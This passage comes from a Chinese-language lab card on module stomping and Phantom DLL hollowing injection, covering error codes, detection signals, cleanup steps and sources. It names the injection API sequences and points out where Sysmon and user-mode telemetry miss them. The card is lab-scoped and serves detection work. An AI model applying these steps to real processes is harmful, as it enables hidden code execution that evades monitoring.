| `NtCreateSection` 返回 `STATUS_INVALID_IMAGE_FORMAT`/`STATUS_IMAGE_MACHINE_TYPE_MISMATCH`；`NtCreateThreadEx` 返回校验类 NTSTATUS | 关闭已打开句柄、解除已映射视图并退出 | 3 | `E_VERIFY`（`fatal`） |
| `OpenProcess` 权限不足、`STATUS_ACCESS_DENIED`、配置读取被拒 | 不修改目标，退出 4 | 4 | `E_PERM`（`E_AUTH` 未使用） |
| PID 不存在、诱饵 DLL/载荷文件不存在 | 在改保护前退出；目标 PID 以 `ERROR_INVALID_PARAMETER` 表现为 `E_NOT_FOUND` | 1 | `E_NOT_FOUND` |
| 配置 JSON 语法错误、BOM、非 UTF-8、空文件、超 1 MiB、重复键、顶层非对象、尾随内容 | 文件层拒绝，不接触目标 | 3 | `E_JSON` |
| 配置字段类型不符、环境变量数字解析失败、非 x64 构建、页大小非 4096、自检断言失败 | 配置或平台校验失败 | 3 | `E_VERIFY` |
| 非自检未显式提供 PID、PID 0/4/自身、写模式缺 `--lab-owned`、枚举/路径/导出名非法、`--unmap` 未配 phantom、显式配置不存在、JSON 数值负数/小数/溢出 | 参数校验失败 | 1 | `E_ARG` |

## 对应检测观测

以下观测点按库内 [进程注入家族检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md) 第 1、2、5 节、[Sysmon 日志采集](../../../检测响应/Sysmon日志采集/README.md) 与 [Windows 日志分析](../../../检测响应/Windows日志分析/README.md) 整理；本卡为静态撰写与文档核对，**未在实机采集事件**，事件号与字段名以目标 Windows 版本 manifest 与 Sysmon 配置为准，各条“规则名/阈值”均为**写卡时回填**，不编造已有库内规则引用。

- **内存与磁盘不一致（核心信号）**：本卡两变体在覆写后都会使目标进程内“基址 + `.text` RVA”的页面字节与磁盘 `<DECOY_DLL>` 的 `.text` 原始数据不同（本程序用 `verifyTextAndPath` 的 SHA-256 `equal=1 → 0` 演示）。可在隔离靶场用 `ReadProcessMemory`/调试器/pe-sieve 类工具对目标映像页与磁盘文件逐节比较，或在采集后离线对目标内存 dump 与磁盘 DLL 做节级哈希。误报来自合法热补丁、调试断点（`0xCC`）、CET/CFG 运行期修补与局部重定位；对合法签名 DLL 修改 `.text` 后仍显示原签名与模块路径，不能只看签名判断。对应检测规则名与阈值**写卡时回填**。
- **Sysmon 7（ImageLoad）与加载后代码页改写**：变体 A 在 `LoadLibraryW` 远线程之后出现 Sysmon 7 `ImageLoad`（`ImageLoaded` 为 `<DECOY_DLL>` 路径、`Signed`/`Signature` 视 DLL 来源为合法或未签名、`Hashes` 记录磁盘文件哈希、`ProcessGuid`/`ProcessId` 为目标）；随后的代码页 RWX 保护翻转本身不直接产生 Sysmon 7 新事件，但“同一进程短时间内加载合法 DLL 并把其 `.text` 改为 RWX/发生写时复制”应与后续线程/写入事件关联。变体 B 仅 `NtCreateSection(SEC_IMAGE)` + `NtMapViewOfSection`，不经过 `LdrLoadDll`，通常不产生 Sysmon 7，也不能在模块列表中看到该项；若产品使用内核映像加载回调，可能另有事件，写卡时未实测。对应规则名与阈值**写卡时回填**。
- **Sysmon 10（ProcessAccess）与 Sysmon 8（CreateRemoteThread）**：写模式以 `PROCESS_VM_OPERATION|PROCESS_VM_WRITE|PROCESS_VM_READ|PROCESS_QUERY_INFORMATION|PROCESS_QUERY_LIMITED_INFORMATION|PROCESS_CREATE_THREAD` 打开目标，Sysmon 10 可见对应 `GrantedAccess` 掩码（如 `0x1428` 附近组合，随访问位与日志格式变化）与 `SourceImage`/`TargetImage`；检查模式仅查询与读位。变体 A 的 `CreateRemoteThread` 起点为 `kernel32!LoadLibraryW`（加载）与 `kernel32!FreeLibraryW`（可选卸载），执行起点为“模块基址 + 覆写导出 RVA”（落于 `MEM_IMAGE` 映像内而非私有页）；变体 B 用 `NtCreateThreadEx` 从节映射入口启动，Sysmon 8 可能不覆盖 `NtCreateThreadEx`，但 ETW-TI/EDR 线程创建事件可见起点落于非 PEB 模块表的映像地址。对应规则名与阈值**写卡时回填**。
- **ETW-TI 页保护与写入**：`Microsoft-Windows-Threat-Intelligence`（需专用消费者与内核许可，普通 Sysmon 会话不可见）中 `NtProtectVirtualMemory` 可见 `BaseAddress` 落在 `MEM_IMAGE` 的 `.text` 页、`OldProtect` 为 RX（`0x20`）或写时复制语义、`NewProtect` 为 `PAGE_EXECUTE_READWRITE`（`0x40`），随后恢复 `0x20`；并可见 `NtWriteVirtualMemory`/`NtFlushInstructionCache` 对同一映像页操作，变体 B 另有 `NtCreateSection`（`AllocationAttributes` 含 `SEC_IMAGE`）与 `NtMapViewOfSection` 跨进程映射。调用栈与 `Rip` 落在注入端模块或基础 API 上；若使用直接/间接系统调用或内核 EDR 回调，用户态 API 遥测可能缺失。`NtQueryVirtualMemory(MemoryMappedFilenameInformation)` 的检测用途是确认可疑可执行视图的真实文件来源（甚至可提示设备路径与实际文件名），可作为内存扫描的补充。对应规则名与阈值**写卡时回填**。
- **进程内存扫描与 VAD 特征**：变体 A 目标中出现“已正常加载的诱饵 DLL 其 `.text` 内容异常/高熵/含非原文件字节”，PEB 模块链表与模块列表仍有该 DLL；变体 B 目标中存在 `MEM_IMAGE` 可执行视图，其 `MemoryMappedFilenameInformation` 指向磁盘 DLL，但模块列表中没有对应模块条目、无 `DllMain` 初始化痕迹、未解析的载荷部分可能呈现异常字节；`--unmap` 后视图消失但线程若未结束会崩溃或已退出，`--restore` 后 `.text` 摘要恢复与磁盘一致。扫描器需区分合法映像、JIT 页与热补丁；`SYSTEM_INFO`/`QueryWorkingSetEx` 类查询可辅助判断页是否为写时复制后的私有页。对应规则名与阈值**写卡时回填**。
- **文件与句柄审计**：变体 B 的 `CreateFileW` 读取 `<DECOY_DLL>` 在操作端/目标所在主机上表现为文件只读打开（Sysmon 11 是否记录只读打开取决于配置；文件审计 4656/4663 需开启对象访问 SACL），随后出现 `\Device\HarddiskVolumeN` 设备路径的节对象映射；变体 A 的 `LoadLibraryW` 会在目标侧产生 DLL 文件读取/映射与 `FreeLibraryW` 卸载（若 `--restore`）。`LoadLibraryW` 远线程前对路径缓冲的 `VirtualAllocEx(PAGE_READWRITE)` 属私有非可执行页，通常仅 ETW-TI 分配事件可见。对应规则名与阈值**写卡时回填**。
- **失败与被拒的观测**：开启 ACG（`ProcessDynamicCodePolicy`）或 CIG 强制策略时，`VirtualProtectEx` 写映像代码页可能失败并返回 `ERROR_ACCESS_DENIED`/`ERROR_NOACCESS`，在 EDR 遥测里表现为被拒绝的页保护变更尝试；`IsProcessCritical`/关键进程/自身 PID 拒绝发生在本程序侧，目标上只有 `OpenProcess` 关注。若目标已卸载模块或解除映射，后续读写失败产生 `ERROR_PARTIAL_COPY`，不应误判为注入成功。对应规则名与阈值**写卡时回填**。
- **ATT&CK 回填与库内映射**：模块镂空与 Phantom DLL hollowing 归入 `T1055`（Process Injection，<https://attack.mitre.org/techniques/T1055/>），需求行明确“无独立子技术”，写卡时按官方页面核对，不编造子技术 ID；Process Hollowing（`T1055.012`）是经典映像替换子技术，可作对照但不等同于本卡的“已加载模块镂空/映像节映射”。库内机制与观测方向见 [进程注入家族检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md)（第 1 节 Process Hollowing/反射加载行、第 2 节 Sysmon 10/7/8 规则方向、第 5 节盲区）与 [Section 映射注入代码卡](../../../检测响应/免杀与终端规避/代码卡/注入/Section映射注入.md)；更细的检测规则映射条目**写卡时回填**。

## 清理与回滚

- 程序内自动回滚：写模式从打开目标到线程启动前，任何 `CardError`/标准异常都会触发 `LabGuard` 析构调用 `rollbackAll`：若已覆写代码页，先经 `restorePatchBytes` 把 `g_origBytes` 写回、恢复 `PAGE_EXECUTE_READ` 并 `FlushInstructionCache`；若变体 A 已加载模块，远线程 `FreeLibraryW` 收回本卡引用；若变体 B 已映射视图，调用 `NtUnmapViewOfSection` 解除；结果记 `rollback.done`。回滚本身失败（目标已退出、模块已卸载、页不可写）时对应位为 `0` 并记 `rollback.error`/`module.unload_failed`/`phantom.unmap_failed`，此时终止自建靶进程或恢复测试虚拟机快照，不手工修补系统 DLL。
- 正常收尾：默认（无 `--restore`/`--unmap`）保留目标内改动用于观察检测信号；观察结束后结束自建靶测试进程（`Stop-Process -Id <TARGET_PID>`）即可回收全部目标内模块、视图与线程。需要保留靶进程继续运行时可先单独运行 `--inspect-only` 记录 `verify.text equal=0` 证据，再用 `--restore`（变体 A 可同时 `FreeLibraryW`）恢复原字节与 RX 使 `.text` 与磁盘一致，或用 `--unmap`（变体 B 且线程已结束）解除视图；注意 `--restore`/`--unmap` 只在启动线程时线程于 `--wait-ms` 内结束才生效，超时会跳过并告警，此时仍以结束靶进程为准。
- 复验方法：写模式结束后在靶场执行 `模块镂空与PhantomDLL.exe --inspect-only --pid <TARGET_PID> --decoy <DECOY_DLL> --lab-owned`（若目标仍存活且模块/视图仍在），确认 `verify.text` 的 `equal` 位符合当前预期（保留改动为 0、恢复后为 1），`verify.path` 指向诱饵 DLL 基名；变体 B 未进模块表时 `inspect.ok ... not loaded` 属预期，不应据此判断注入失败，可配合 `VirtualQueryEx`/调试器检查节映射视图。检查后复核操作端 `stderr` 日志中无未处理的 `rollback.error` 与 `module.unload_failed`。
- 删除测试产物：删除编译产生的 `模块镂空与PhantomDLL.exe`、`.obj`、重定向的 `verify.jsonl`/日志文件、临时 `cskf.json`、自备 `decoy.dll` 与测试载荷文件（如有副本）；核对仓库中只保留本卡 Markdown，不提交二进制、日志、配置或抓包。
- 恢复靶场环境：关闭本次启动的自建靶测试进程与任何附加调试器；清除当前 shell 临时设置的 `CSKF_CONFIG`、`CSKF_TARGET_PID`、`CSKF_DECOY_DLL`、`CSKF_SHELLCODE_FILE`、`CSKF_PAYLOAD_PE`、`CSKF_LOG_LEVEL`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset CSKF_CONFIG CSKF_TARGET_PID CSKF_DECOY_DLL CSKF_SHELLCODE_FILE CSKF_PAYLOAD_PE CSKF_LOG_LEVEL`）；若为采集临时启用 Sysmon 配置、ETW 会话或审计策略，用备份恢复并停止自建会话、删除采集到的 `.etl`/`.evtx` 副本；若做过页保护/模块状态改动且目标无法恢复，直接从测试前快照回滚虚拟机。
- 仓库与协作清理：本次按任务限制只写本卡文件，不改 `README.md`、待办清单或其他文件；交付后由维护者按 [RED-C2X-HANDOFF.md](../../../../RED-C2X-HANDOFF.md) 与本目录 README 的维护约定更新状态与导航。

## 来源与许可

### 库内文件

- [数据契约](../../../../项目文档/数据契约.md)（卡头 7 字段、代码单元分段、收尾四节与写入边界）、[写作规范](../../../../项目文档/写作规范.md)（写法与详尽注释要求）。
- [代码卡组装公共约定](../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符表、四层配置注入、JSON Lines 字段、退出码 0–4 与错误短码、依赖基线）。
- [RED-C2X-HANDOFF.md](../../../../RED-C2X-HANDOFF.md)（R-C2X-155 需求行与完成标准；本卡未修改清单状态）。
- [进程注入家族检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md)、[Sysmon 日志采集 README](../../../检测响应/Sysmon日志采集/README.md)、[Windows 日志分析](../../../检测响应/Windows日志分析/README.md)、[Sigma 规则 README](../../../检测响应/Sigma规则/README.md)、[YARA 文件规则 README](../../../检测响应/YARA文件规则/README.md)：注入家族观测面、Sysmon 事件号与字段、日志侧判读方向。
- [Section 映射注入代码卡](../../../检测响应/免杀与终端规避/代码卡/注入/Section映射注入.md)、[线程执行劫持](线程执行劫持.md)、[特殊用户APC注入](特殊用户APC注入.md)、[控制通道与远程任务代码卡 README](README.md)：相邻机制对比与本目录格式参照。
- [Sleep 混淆代码卡范例（Ekko计时器）](../../../检测响应/免杀与终端规避/代码卡/规避/sleep/Ekko计时器.md)：D02 四层配置、自检、回滚守卫与收尾格式参照（未复制代码）。

### 官方文档与标准（取得日期 2026-12-22 至 2026-12-23）

| 标题 | 发布者 | 原始地址 | 版本/说明 | 许可 |
| --- | --- | --- | --- | --- |
| VirtualProtectEx function、WriteProcessMemory function、FlushInstructionCache function、CreateRemoteThread function | Microsoft Learn（Win32 API 文档） | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotectex> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-writeprocessmemory> ；<https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-flushinstructioncache> ；<https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createremotethread> | 以官方在线文档为准；失败返回与错误码、保护常量 `PAGE_EXECUTE_READ`/`PAGE_EXECUTE_READWRITE` | 文档 CC BY 4.0 |
| EnumProcessModules function、GetModuleInformation function、GetModuleFileNameExW function | Microsoft Learn（SdkDll / psapi） | <https://learn.microsoft.com/en-us/windows/win32/api/psapi/nf-psapi-enumprocessmodules> ；<https://learn.microsoft.com/en-us/windows/win32/api/psapi/nf-psapi-getmoduleinformation> ；<https://learn.microsoft.com/en-us/windows/win32/api/psapi/nf-psapi-getmodulefilenameexw> | 以官方在线文档为准；`MODULEINFO` 提供 `lpBaseOfDll`/`SizeOfImage` | 文档 CC BY 4.0 |
| NtCreateSection、NtMapViewOfSection、NtUnmapViewOfSection、NtCreateThreadEx、NtQueryVirtualMemory（MemoryMappedFilenameInformation） | Microsoft / Windows DDK 文档与 ntdll 导出 | <https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-ntcreatesection> ；<https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-ntmapviewofsection> ；<https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-ntunmapviewofsection> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-queryvirtualmemory> | 以官方文档与目标版本 ntdll 为准；`SEC_IMAGE`、`ViewShare`、`STATUS_IMAGE_NOT_AT_BASE` 信息类状态按文档与常见实现说明，未实机复测 | 文档 CC BY 4.0 |
| IsProcessCritical function、QueryFullProcessImageNameW function、IsWow64Process2 function | Microsoft Learn（processthreadsapi / processthreadsapi） | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-isprocesscritical> ；<https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-queryfullprocessimagenamew> ；<https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-iswow64process2> | 以官方在线文档为准；最低系统版本按 `_WIN32_WINNT 0x0A00` 选用 | 文档 CC BY 4.0 |
| BCryptOpenAlgorithmProvider、BCryptHashData、BCryptFinishHash（CNG SHA-256） | Microsoft Learn（bcrypt） | <https://learn.microsoft.com/en-us/windows/win32/api/bcrypt/nf-bcrypt-bcryptopenalgorithmprovider> | 以官方在线文档为准；用于本地 `.text` SHA-256 对照 | 文档 CC BY 4.0 |
| Windows SDK / MSVC 工具集下载与版本说明 | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> ；<https://visualstudio.microsoft.com/vs/> | Windows SDK 10.0.22621；MSVC 19.3x（按 D02 第 8 节基线，实际版本以 `cl` 输出为准） | 官方文档与工具许可见对应页面 |
| MITRE ATT&CK：T1055 Process Injection（含子技术总览） | The MITRE Corporation | <https://attack.mitre.org/techniques/T1055/> | 页面版本以官方站点为准；模块镂空与 Phantom DLL 无独立子技术，写卡时已按需求行核对，子技术编号以官方页面为准 | CC BY-SA 4.0（编号与名称仅作出处标注） |
| RFC 8259 JSON、RFC 9110 HTTP Semantics（错误状态码参照） | IETF / RFC Editor | <https://www.rfc-editor.org/rfc/rfc8259> ；<https://www.rfc-editor.org/rfc/rfc9110> | RFC 8259（STD 90，2017-12）；RFC 9110（STD 97，2022-06） | IETF Trust 文档许可 |

### 许可

本文与所附 C++17 源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、API 名称、事件编号、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对；本卡源码不包含任何上游注入工具代码，也未并入真实恶意载荷、编译产物或凭据。示例时间戳、PID、基址、摘要与 `selftest` 输出为设计值或离线断言，不冒充靶场实测；`<DECOY_DLL>` 仅为自备或系统合法 DLL 的占位说明，不鼓励对第三方进程或生产环境使用。
取得日期：2026-12-23。
